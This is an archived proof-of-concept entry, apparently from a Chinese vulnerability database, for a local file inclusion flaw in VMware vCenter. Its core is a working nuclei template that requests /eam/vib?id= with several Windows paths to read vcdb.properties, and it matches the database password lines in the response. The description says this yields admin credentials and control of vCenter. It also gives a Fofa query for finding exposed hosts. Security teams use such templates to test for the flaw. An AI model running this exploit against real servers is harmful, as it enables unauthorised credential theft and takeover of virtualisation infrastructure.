---
title: 'vmware-vcenter-lfi: VMware vCenter - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: vmware
product: VMware vCenter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-vcenter-lfi.yaml
biupoc_url: https://poc.biu.life/ti/06GP54VxFfQ37eIolExAWv51AkscpfHptixqT4YqDVHFIgo24Otz8yMu8tFD1BWMJ5d46kGdkeVdBAd2TIIMxIX0Alui0LSQn1b8
references:
- https://s4e.io/tools/vmware-vcenter-local-file-inclusion-scanner
- https://www.acunetix.com/vulnerabilities/web/unauthenticated-arbitrary-file-read-vulnerability-in-vmware-vcenter/
- https://beaglesecurity.com/blog/vulnerability/vmware-vcenter-lfi-for-linux-appliances.html
- https://s4e.io/tools/linux-vmware-vcenter-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2013/CVE-2013-5528.yaml
- https://developer.volcengine.com/articles/7399870983362445366
- https://cloud.tencent.com/developer/article/2204664
---

# vmware-vcenter-lfi: VMware vCenter - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/06GP54VxFfQ37eIolExAWv51AkscpfHptixqT4YqDVHFIgo24Otz8yMu8tFD1BWMJ5d46kGdkeVdBAd2TIIMxIX0Alui0LSQn1b8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VMware vCenter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware vCenter 存在任意文件读取漏洞，可读取 vCenter 配置文件获得管理帐号密码进而控制 vCenter 平台及其管理的虚拟机集群。由于 EAM 用户运行该存在漏洞的服务（非域用户），因此不存在 NTLM Relay 等中继攻击风险。Fofa: title="ID_VC_Welcome"

## PoC

```yaml
id: vmware-vcenter-lfi

info:
  name: VMware vCenter - Local File Inclusion
  author: dwisiswant0
  severity: high
  description: VMware vCenter is vulnerable to local file inclusion.
  reference:
    - https://kb.vmware.com/s/article/7960893
    - https://twitter.com/ptswarm/status/1316016337550938122
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22,CWE-73
  metadata:
    max-request: 3
  tags: vmware,lfi,vcenter,vuln

http:
  - raw:
      - |
        GET /eam/vib?id={{path}}\vcdb.properties HTTP/1.1
        Host: {{Hostname}}

    payloads:
      path:
        - "C:\\ProgramData\\VMware\\VMware+VirtualCenter" # vCenter Server 5.5 and earlier (Windows 2008)
        - "C:\\Documents+and+Settings\\All+Users\\Application+Data\\VMware\\VMware+VirtualCenter" # Other Windows versions
        - "C:\\ProgramData\\VMware\\vCenterServer\\cfg\\vmware-vpx" # vCenter Server => 6.0

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "(?m)^(driver|dbtype|password(\\.encrypted)?)\\s="

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ac3e187c065cd32436ca6c1800c4fd8b4f6caccad14d10e3ec5713c881bc8cb9022100e1cb51be6913f67bbacead0c94ff01aea91fc3683d4e3319b0e5a12f104b5db0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vmware-vcenter-lfi-vmware-vcenter-local-file-inclusion.yaml`](../../pocs/2025/2025_vmware-vcenter-lfi-vmware-vcenter-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-vcenter-lfi.yaml
- https://s4e.io/tools/vmware-vcenter-local-file-inclusion-scanner
- https://www.acunetix.com/vulnerabilities/web/unauthenticated-arbitrary-file-read-vulnerability-in-vmware-vcenter/
- https://beaglesecurity.com/blog/vulnerability/vmware-vcenter-lfi-for-linux-appliances.html
- https://s4e.io/tools/linux-vmware-vcenter-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2013/CVE-2013-5528.yaml
- https://developer.volcengine.com/articles/7399870983362445366
- https://cloud.tencent.com/developer/article/2204664
